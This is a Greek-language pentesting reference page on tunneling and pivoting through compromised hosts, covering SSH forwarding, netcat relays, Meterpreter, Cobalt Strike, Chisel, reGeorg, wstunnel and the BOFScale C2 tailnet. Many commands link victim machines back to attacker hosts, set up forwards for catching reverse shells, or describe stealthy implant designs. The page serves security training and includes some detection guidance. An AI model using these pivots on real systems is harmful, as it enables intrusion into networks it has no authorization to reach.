# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Διοχέτευση και προώθηση θυρών

{{#include ../banners/hacktricks-training.md}}

Για να δημοσιεύσετε μια τοπική υπηρεσία HTTP ή TCP μέσω δημόσιου αναμεταδότη, δείτε την [έκθεση τοπικών υπηρεσιών στο διαδίκτυο](expose-local-to-the-internet.md). Αυτό το κεφάλαιο καλύπτει την προώθηση και τη μετάβαση μεταξύ κεντρικών υπολογιστών.

## <span class="translation-source-anchor" id="nmap-tip"></span>Συμβουλή για το Nmap

> [!WARNING]
> Η υποστήριξη διακομιστή μεσολάβησης του Nmap περιορίζεται στις συνδέσεις TCP και δεν επηρεάζει τις σαρώσεις ping, θυρών ή ανίχνευσης λειτουργικού συστήματος. Όταν ο σαρωτής βρίσκεται πίσω από διακομιστή μεσολάβησης SOCKS, **απενεργοποιήστε την ανακάλυψη κεντρικών υπολογιστών** (`-Pn`) και χρησιμοποιήστε μια **σάρωση σύνδεσης TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Κεντρικός υπολογιστής -> Jump -> InternalA -> InternalB**

Η τελική εντολή χρησιμοποιεί τις επιλογές `-u` και `-i` του Evil-WinRM για να προσδιορίσει τον λογαριασμό και τον κεντρικό υπολογιστή WinRM· η προεπιλεγμένη θύρα WinRM είναι η 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

Το OpenSSH μπορεί να προωθεί συνδέσεις X11, αυθαίρετες θύρες TCP και υποδοχές τομέα Unix μέσω του κρυπτογραφημένου καναλιού του.<sup>[[6]](#references)</sup>

Γραφική σύνδεση SSH (X)

Το `-Y` ενεργοποιεί την προώθηση έμπιστου X11 και το `-C` ζητά συμπίεση των προωθούμενων δεδομένων.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Απομακρυσμένο Port2Port

Άνοιγμα νέας θύρας στον διακομιστή SSH --> Άλλη θύρα

Η απομακρυσμένη προώθηση (`-R`) ακούει στον διακομιστή SSH και συνδέεται με την τοπική πλευρά· η ρητή διεύθυνση δέσμευσης καθορίζει ποιες διεπαφές μπορούν να έχουν πρόσβαση σε αυτήν την ακρόαση.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Τοπική θύρα --> Παραβιασμένος κεντρικός υπολογιστής (SSH) --> Third_box:Port

Η τοπική προώθηση (`-L`) ακούει στον πελάτη και συνδέεται με τον προορισμό από την πλευρά του διακομιστή SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Θύρα προς δίκτυο κεντρικών υπολογιστών (proxychains)

Τοπική θύρα --> Παραβιασμένος κεντρικός υπολογιστής (SSH) --> Οπουδήποτε

Η δυναμική προώθηση (`-D`) δημιουργεί έναν τοπικό ακροατή SOCKS4/SOCKS5, οι συνδέσεις του οποίου ανοίγονται από την απομακρυσμένη πλευρά.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Πολλαπλά άλματα με ProxyJump

Το `-J`/`ProxyJump` συνδέεται με τον στόχο μέσω ενός ή περισσότερων κεντρικών υπολογιστών-αλμάτων, διαχωρισμένων με κόμματα. Οι επιλογές προώθησης εξακολουθούν να ανήκουν στην τελική σύνδεση SSH, επομένως ο ακροατής SOCKS παρακάτω ανοίγει συνδέσεις προς προορισμούς από το `internal-target`, όχι από το πρώτο bastion. Έτσι αποφεύγετε τη σύνδεση σε έναν ενδιάμεσο υπολογιστή και την εκκίνηση ενός δεύτερου προγράμματος-πελάτη SSH εκεί.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Οι επιλογές που αφορούν συγκεκριμένους υπολογιστές για τα μηχανήματα μετάβασης πρέπει να τοποθετούνται στο `~/.ssh/config`· οι ρυθμίσεις της γραμμής εντολών που προορίζονται για τον υπολογιστή-στόχο δεν εφαρμόζονται αυτόματα στους ενδιάμεσους υπολογιστές.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Αντίστροφη προώθηση θυρών

Αυτό είναι χρήσιμο για τη λήψη αντίστροφων κελυφών από εσωτερικούς υπολογιστές μέσω μιας DMZ στον υπολογιστή σας:

Η ρύθμιση `GatewayPorts` του διακομιστή ελέγχει αν μια απομακρυσμένη προώθηση μπορεί να δεσμεύσει διεύθυνση πέρα από τη διεπαφή loopback· η προεπιλεγμένη τιμή της είναι `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Σήραγγα VPN

Αυτό το παράδειγμα, που απαιτεί δικαιώματα root, δημιουργεί συσκευές σήραγγας και στους δύο υπολογιστές. Ο διακομιστής πρέπει να επιτρέπει την προώθηση tun και ο επιλεγμένος λογαριασμός πρέπει να έχει πρόσβαση στη συσκευή tun· εδώ, ένας τρόπος χρήσης του λογαριασμού `root` είναι η ρύθμιση `PermitRootLogin yes`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Ενεργοποιήστε την προώθηση στην πλευρά του διακομιστή

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Ορίστε μια νέα διαδρομή στην πλευρά του πελάτη

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Ασφάλεια – Επίθεση Terrapin (CVE-2023-48795)**  
> Το OpenSSH 9.6 πρόσθεσε μια επέκταση strict-KEX για την αντιμετώπιση της επίθεσης Terrapin, η οποία εκμεταλλεύεται την ακεραιότητα στα αρχικά στάδια της μεταφοράς. Ενημερώστε και τα δύο ομότιμα συστήματα όπου είναι δυνατό και ακολουθήστε τις οδηγίες του προμηθευτή για παλαιότερες υλοποιήσεις, αντί να θεωρείτε ότι ένα προωθημένο κανάλι προστατεύεται μόνο και μόνο λόγω της έκδοσης.<sup>[[8]](#references)</sup>

## SSHUTTLE

Μπορείτε να **διοχετεύσετε** μέσω **ssh** όλη την **κίνηση** προς ένα **υποδίκτυο** μέσω ενός υπολογιστή.\
Για παράδειγμα, για προώθηση όλης της κίνησης προς το 10.10.10.0/24

Το `sshuttle` παρέχει διαφανή διαμεσολάβηση μέσω SSH και υποστηρίζει την επιλογή υποδικτύων και μιας προσαρμοσμένης εντολής SSH, όπως φαίνεται παρακάτω.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Σύνδεση με ιδιωτικό κλειδί

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Η εντολή `portfwd` του Metasploit υποστηρίζει τοπική και απομακρυσμένη προώθηση, ενώ η μονάδα διακομιστή μεσολάβησης SOCKS προορίζεται για χρήση με διαδρομές συνεδρίας ή με το `autoroute` και, στα παραδείγματα αυτά, ακούει από προεπιλογή στη θύρα 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Τοπική θύρα --> Παραβιασμένος υπολογιστής (ενεργή συνεδρία) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Ένας άλλος τρόπος:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Το Beacon του Cobalt Strike μπορεί να αναμεταδίδει συνδέσεις SOCKS4a/SOCKS5 μέσω ενός Beacon· το `rportfwd` δεσμεύει θύρα στον παραβιασμένο υπολογιστή, ενώ το `rportfwd_local` ξεκινά τη σύνδεση προς τον προορισμό από το πρόγραμμα-πελάτη του Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Διακομιστής μεσολάβησης SOCKS

Ανοίξτε μια θύρα στον Team Server στις διεπαφές που θα πρέπει να δρομολογούν την κίνηση μέσω του Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Σε αυτήν την περίπτωση, η **θύρα ανοίγει στον κεντρικό υπολογιστή του Beacon**, όχι στον Team Server, και η κίνηση αποστέλλεται στον Team Server και από εκεί στον καθορισμένο κεντρικό υπολογιστή:θύρα.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Το εγχειρίδιο για την αντίστροφη προώθηση θυρών επισημαίνει την εξής συμπεριφορά:<sup>[[14]](#references)</sup>

- Η αντίστροφη προώθηση θυρών του Beacon έχει σχεδιαστεί για να **διοχετεύει την κίνηση στον Team Server και όχι για την αναμετάδοση μεταξύ μεμονωμένων μηχανημάτων**.
- Η κίνηση **διοχετεύεται μέσω της κίνησης C2 του Beacon**, συμπεριλαμβανομένων των συνδέσεων P2P.
- Οι υψηλές θύρες συνήθως παρακάμπτουν τους περιορισμούς των προνομιούχων θυρών, αλλά εξακολουθούν να ισχύουν οι πολιτικές του λειτουργικού συστήματος-στόχου και οι υφιστάμενες υπηρεσίες ακρόασης.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port τοπική

> [!WARNING]
> Σε αυτήν την περίπτωση, η **θύρα ανοίγει στον κεντρικό υπολογιστή του Beacon**, όχι στον Team Server, και η **κίνηση αποστέλλεται στον πελάτη Cobalt Strike** (όχι στον Team Server) και από εκεί στον καθορισμένο κεντρικό υπολογιστή:θύρα.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Επίπεδο επικάλυψης Yggdrasil σε χώρο χρήστη με το yggstack

Το [Yggstack](https://github.com/yggdrasil-network/yggstack) συνδέεται στο κρυπτογραφημένο πλέγμα IPv6 του Yggdrasil χωρίς διεπαφή TUN ή δικαιώματα διαχειριστή. Παρέχει έναν τοπικό ακροατή SOCKS5 για συνδέσεις στο επίπεδο επικάλυψης και προώθηση TCP και προς τις δύο κατευθύνσεις.<sup>[[64]](#references)</sup> Ένα pivot πρέπει να έχει πρόσβαση σε έναν διαμορφωμένο ομότιμο κόμβο, και το τελικό σημείο του χειριστή πρέπει επίσης να συνδεθεί στο πλέγμα για να έχει πρόσβαση στη διεύθυνσή του στο επίπεδο επικάλυψης.<sup>[[65]](#references)</sup>

Δημιουργήστε μια διαμόρφωση και προσθέστε ένα URI προσβάσιμου ομότιμου κόμβου στην ενότητά της `Peers`, και, στη συνέχεια, επιλέξτε τη λειτουργία ακροατή SOCKS ή έκθεσης απομακρυσμένης θύρας.<sup>[[64]](#references)[[65]](#references)</sup> Η δεύτερη εκθέτει μια υπηρεσία που είναι συνδεδεμένη στη διεύθυνση `127.0.0.1:8080` στη θύρα `18080` της διεύθυνσης Yggdrasil του κόμβου, όχι στο συνηθισμένο Διαδίκτυο. Σε ένα δημόσιο πλέγμα, άλλοι κόμβοι του επιπέδου επικάλυψης μπορεί να έχουν πρόσβαση στην εκτεθειμένη υπηρεσία, επομένως η σύνδεση με έναν ομότιμο κόμβο δεν αποτελεί όριο ελέγχου πρόσβασης.<sup>[[64]](#references)[[66]](#references)</sup> Οι παρακάτω εντολές είναι εναλλακτικές εκτελέσεις του ίδιου κόμβου.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Ένας πράκτορας Go μπορεί να ενσωματώσει τη στοίβα χώρου χρήστη αντί να εκκινήσει ξεχωριστή διεργασία `yggstack`. Η ESET τεκμηρίωσε μια υλοποίηση που δημιουργούσε νέα ταυτότητα Ed25519 σε κάθε εκκίνηση, αλλάζοντας τη διεύθυνση IPv6 στο επίπεδο επικάλυψης, και όριζε κενά τα `NodeInfo` και `NodeInfoPrivacy` για να περιορίσει τα μεταδεδομένα κόμβου που αποκαλύπτονταν. Επικοινωνούσε με ένα τελικό σημείο HTTPS εντός του πλέγματος και μπορούσε να εκθέσει έναν τοπικό ακροατή TCP μέσω της διεύθυνσής του στο επίπεδο επικάλυψης.<sup>[[64]](#references)[[67]](#references)</sup>

Το επίπεδο επικάλυψης μπορεί να αποκρύψει τον τελικό προορισμό από μια συνηθισμένη εικόνα της εξερχόμενης κίνησης, αλλά όχι τις συνδέσεις με ομότιμους κόμβους ή τη διεύθυνση IP προέλευσης που είναι ορατή στους άμεσα συνδεδεμένους ομότιμους κόμβους. Το Yggdrasil δεν παρέχει ανωνυμία.<sup>[[66]](#references)[[67]](#references)</sup> Για τη διάκριση μεταξύ κρυπτογραφημένης μεταφοράς και ανωνυμίας, ανατρέξτε στην ενότητα [ιδιωτικότητα δικτύου και ανώνυμη συνδεσιμότητα](../privacy/network-privacy-and-anonymous-connectivity.md).

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: προώθηση TCP σε χώρο χρήστη χωρίς λογαριασμό

Το Tailcat χρησιμοποιεί το επίπεδο δεδομένων WireGuard/διέλευσης NAT/DERP του Tailscale χωρίς το επίπεδο ελέγχου του Tailscale. Δεν απαιτεί ούτε λογαριασμό Tailscale ούτε δικαιώματα διαχειριστή και δεν εγκαθιστά διαδρομές στον κεντρικό υπολογιστή ούτε αλλάζει το DNS. Σε αντίθεση με το [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) ή το ενσωματωμένο [tailnet του BOFScale](#bofscale---cdn-fronted-in-process-tailnet), ο διακομιστής κοινοποιεί μια *διεύθυνση tailcat* μέσω άλλου καναλιού. Ο πελάτης χρησιμοποιεί αυτήν τη διεύθυνση για να συνδεθεί σε μια θύρα που εξυπηρετεί ο απομακρυσμένος κόμβος.<sup>[[62]](#references)</sup>

Για μια υπηρεσία TCP που ήδη ακούει στη θύρα `4444` του απομακρυσμένου κόμβου, εκκινήστε εκεί το `serve` και δώστε τη διεύθυνση που εμφανίζει στο `forward` στον πελάτη. Η δεύτερη εντολή δεσμεύει από προεπιλογή τη διεύθυνση `127.0.0.1:18080`, οπότε μια τοπική διεργασία που υποστηρίζει μόνο κανονικές υποδοχές TCP μπορεί να συνδεθεί σε αυτήν τη θύρα loopback, ενώ το Tailcat μεταφέρει την κίνησή της στην απομακρυσμένη θύρα `4444`.<sup>[[62]](#references)</sup> Οι αριθμοί θυρών δεν είναι ειδικοί για το Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Η διεύθυνση περιέχει το δημόσιο κλειδί WireGuard του διακομιστή και, από προεπιλογή στις τρέχουσες εκδόσεις, ένα προμοιρασμένο κλειδί. Αντιμετωπίστε την ως διαπιστευτήριο: ένας διακομιστής χωρίς περιορισμούς αποδέχεται έναν ομότιμο που γνωρίζει τη διεύθυνση. Μια εφήμερη διεύθυνση παύει να λειτουργεί όταν τερματιστεί ο διακομιστής. Ένα αποθηκευμένο κλειδί `default` κάνει το απλό `serve` να επαναχρησιμοποιεί μια σταθερή διεύθυνση σε επόμενες εκτελέσεις, επομένως ελέγξτε το μήνυμα εκκίνησης και περιορίστε τους πελάτες με `serve --allow`, αν υπάρχει πιθανότητα να εκτεθεί η διεύθυνση.<sup>[[62]](#references)</sup>

Οι συνδέσεις μπορούν να χρησιμοποιούν απευθείας διαδρομή UDP ή αναμεταδότη DERP. Έτσι αποφεύγεται η ανάγκη για αποκλειστικό τομέα C2, αλλά η δραστηριότητα του δικτύου δεν εξαφανίζεται.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - tailnet εντός διεργασίας με προώθηση μέσω CDN

Το [BOFScale](https://github.com/NetSPI/BOFscale) εκτελεί μια τροποποιημένη επικάλυψη Tailscale μέσα σε ένα εμφύτευμα C2 των Windows, χωρίς να εγκαθιστά πρόγραμμα οδήγησης ή υπηρεσία TUN. Τα τρία συστατικά του είναι ένα ασύγχρονο BOF-PE `c-shared` `tailscaled` σε CGo, ένα μικρό BOF-PE C++ που επικοινωνεί με το τοπικό API και μια ασύγχρονη γέφυρα TCP-προς-SOCKS5 `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 και DERP συμβατά με CDN

Το Tailscale χρησιμοποιεί συνήθως ιδιόκτητες αναβαθμίσεις HTTP για το κανάλι ελέγχου TS2021 που βασίζεται στο Noise και για τον αναμεταδότη DERP. Το BOFScale διατηρεί αυτές τις ροές byte, αλλά τις μεταφέρει μέσω WebSocket RFC 6455, χρησιμοποιώντας `Sec-WebSocket-Protocol: ts2021` ή `derp`, ώστε μια προέλευση Headscale/DERP που ελέγχεται από τον χειριστή να μπορεί να βρίσκεται πίσω από ένα CDN που δέχεται μόνο τυπικές αναβαθμίσεις WebSocket. Ο τροποποιημένος πελάτης επαναλαμβάνει τη σύνδεση TS2021 μέσω WebSocket μετά από HTTP `500`, επαναλαμβάνει τη σύνδεση DERP μετά από HTTP `426` και κάνει το πρόγραμμα κλήσης DERP WebSocket να τηρεί τις ρυθμίσεις διακομιστή μεσολάβησης του κεντρικού υπολογιστή· το BOF ορίζει το `TS_DEBUG_DERP_WS_CLIENT=1` για να παραλείψει την πρώτη προσπάθεια, η οποία είναι γνωστό ότι αποτυγχάνει.<sup>[[53]](#references)[[54]](#references)</sup>

Το CDN και ο διακομιστής μεσολάβησης προέλευσης πρέπει να διατηρούν τις αναβαθμίσεις WebSocket για τα `/ts2021` και `/derp`, να προωθούν το `/key` ως συνηθισμένο HTTP και να απενεργοποιούν τα εσωτερικά χρονικά όρια ανάγνωσης/εγγραφής, επειδή οι συνεδρίες αναμετάδοσης μπορεί να παραμένουν ανοιχτές επ' αόριστον. Η παρεχόμενη διαμόρφωση Headscale ενεργοποιεί το `verify_clients`, δημοσιεύει μόνο τον ενσωματωμένο χάρτη DERP του χειριστή και αφήνει το `derp.urls` κενό, ώστε να αποτρέπεται η εφεδρική χρήση αναμεταδοτών που διαχειρίζεται το Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Δαίμονας εντός διεργασίας και έλεγχος μέσω επώνυμου pipe

Αν δεν παρακαμφθεί η προεπιλεγμένη συμπεριφορά, το σημείο εισόδου BOF εκκινεί το `tailscaled` με τις παραμέτρους `-tun=userspace-networking`, `-state mem:` και `-no-logs-no-support` και στη συνέχεια δημιουργεί ένα pipe με όνομα UUID. Ανακατευθύνει τα stdout/stderr της Go μέσω ενός pipe του λειτουργικού συστήματος στο API εξόδου του Beacon, οπότε ολόκληρος ο δαίμονας και ο χρόνος εκτέλεσης της Go παραμένουν στη μνήμη, αλλά η κατάσταση και τα αρχεία καταγραφής δεν εγγράφονται σε κατάλογο του Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Ο ελαφρύς πελάτης αναπαράγει το τοπικό API HTTP/1.0 του Tailscale μέσω αυτού του pipe. Ανοίγει τον αγωγό με `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`, επειδή το επίπεδο `safesocket` του daemon υποδύεται τον πελάτη του αγωγού, στέλνει `Tailscale-Cap: 125` και αντιστοιχίζει το τοπικό API στις λειτουργίες `up`, `down`, `status`, διαφήμισης διαδρομών και τερματισμού.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Μην αποφορτώνετε ένα χειροκίνητα αντιστοιχισμένο Go BOF-PE αφού ζητήσετε από τον daemon να τερματιστεί: τα goroutine του runtime και του συλλέκτη απορριμμάτων μπορεί να συνεχίσουν να εκτελούνται από μνήμη που ο loader αποχαρτογραφεί. Εκτελέστε το `tailscaled` σε μια αναλώσιμη διεργασία και τερματίστε αυτήν τη διεργασία για τον τελικό καθαρισμό.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Γεφυρώστε την κίνηση που προέρχεται από τον κεντρικό υπολογιστή μέσω SOCKS5 σε χώρο χρήστη

Οι εισερχόμενες συνδέσεις tailnet και οι διαφημιζόμενες διαδρομές υποδικτύου λειτουργούν μέσα στη στοίβα δικτύου χώρου χρήστη, αλλά οι συνήθεις διεργασίες στον παραβιασμένο κεντρικό υπολογιστή δεν διαθέτουν διαδρομή OS προς το overlay. Επομένως, το `socksportfwd` ακούει σε μια θύρα TCP προσβάσιμη από το θύμα, διαπραγματεύεται SOCKS5 `NO AUTH` με τον ακροατή του daemon στη διεύθυνση `0.0.0.0:1080`, εκδίδει `CONNECT` για έναν προορισμό tailnet και προωθεί ασύγχρονα την κίνηση και προς τις δύο κατευθύνσεις. Όταν ο προορισμός είναι όνομα MagicDNS, χρησιμοποιεί `ATYP_DOMAIN`, ώστε το `tailscaled` να επιλύει το όνομα χωρίς να το εκθέτει στον resolver των Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Παρακάτω παρουσιάζεται μια ελάχιστη ροή εργασίας χειριστή· τόσο ο κόμβος του χειριστή όσο και το implant πρέπει να χρησιμοποιούν τα τροποποιημένα εκτελέσιμα αρχεία, επειδή το τυπικό Tailscale δεν μπορεί να λειτουργήσει με αυτόν τον σχεδιασμό CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Η τοπική προώθηση μπορεί να διαχωρίσει τον φαινομενικό ακροατή ελέγχου ταυτότητας από το εργαλείο αναμετάδοσης: εξαναγκάστε ένα μηχάνημα να πραγματοποιήσει έλεγχο ταυτότητας στη δεσμευμένη θύρα του παραβιασμένου κεντρικού υπολογιστή και προωθήστε την κίνηση μέσω του tailnet στο `ntlmrelayx`, και στη συνέχεια αναμεταδώστε την προς AD CS, LDAP, HTTP, SMB ή άλλο συμβατό προορισμό. Δείτε την ενότητα [Εξαναγκασμός ελέγχου ταυτότητας NTLM μέσω WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) και την ενότητα [Αναμετάδοση ESC8 στο AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) για τα στάδια που αφορούν συγκεκριμένες ευπάθειες· το BOFScale χρησιμοποιείται μόνο ως μέσο μεταφοράς.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Ανίχνευση

Αναζητήστε τον συνδυασμό και όχι έναν μεμονωμένο αδύναμο δείκτη: runtime Go σε διεργασία που κανονικά δεν βασίζεται σε Go, αγωγό UUID με επιτρεπτικό SDDL `D:(A;;GA;;;WD)`, απροσδόκητο ακροατή SOCKS στη διεύθυνση `0.0.0.0:1080` και μακρόβια TLS WebSocket προς διευθύνσεις CDN. Με επιθεώρηση TLS, επισημάνετε τις τιμές `Sec-WebSocket-Protocol: derp` ή `ts2021`, όταν η διεργασία στην οποία ανήκουν δεν είναι εξουσιοδοτημένη υπηρεσία `tailscaled`. Οι κανόνες `bofscale.yar` του αποθετηρίου παρέχουν υπογραφές μνήμης και για τα τρία στοιχεία BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Το έργο παρέχει τερματικά σημεία σηράγγων όπως τα `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` και `tunnel.php`· ανεβάστε ένα υποστηριζόμενο τερματικό σημείο πριν εκκινήσετε τον τοπικό διακομιστή μεσολάβησης.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Μπορείτε να το κατεβάσετε από τη σελίδα εκδόσεων του [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Το Chisel μεταφέρει κίνηση TCP/UDP μέσω HTTP χρησιμοποιώντας σύνδεση προστατευμένη με SSH· χρησιμοποιήστε συμβατές εκδόσεις πελάτη/διακομιστή και επαληθεύστε τη σύνταξη των εντολών για την επιλεγμένη έκδοση.<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Προώθηση θυρών

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

Το [`wstunnel`](https://github.com/erebe/wstunnel) μεταφέρει στατικές ή δυναμικές προωθήσεις μέσω WebSocket, HTTP/2 ή WebTransport (HTTP/3 μέσω QUIC). Οι τρέχουσες εκδόσεις υποστηρίζουν TCP, UDP, υποδοχές Unix, stdio, SOCKS5, διαμεσολάβηση HTTP και ακροατές διαφανούς διαμεσολάβησης Linux, τόσο σε λειτουργία προώθησης όσο και αντίστροφης.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Αντίστροφη προώθηση μέσω SOCKS5

Εκτελέστε τον διακομιστή στον επιτιθέμενο και κάντε την προώθηση να συνδεθεί εξερχόμενα με `-R`. Σε αυτήν την κατεύθυνση, ο ακροατής SOCKS5 δημιουργείται στον **διακομιστή** , ενώ οι αιτούμενες συνδέσεις ξεκινούν από το δίκτυο του **πελάτη/κόμβου προώθησης** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Μια αντίστροφη στατική προώθηση χρησιμοποιεί την ίδια κατεύθυνση. Για παράδειγμα, η ακόλουθη εντολή εκθέτει το `10.10.10.20:445`, όπως είναι προσβάσιμο από τον κόμβο προώθησης, στη θύρα `8445` του loopback του επιτιθέμενου:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
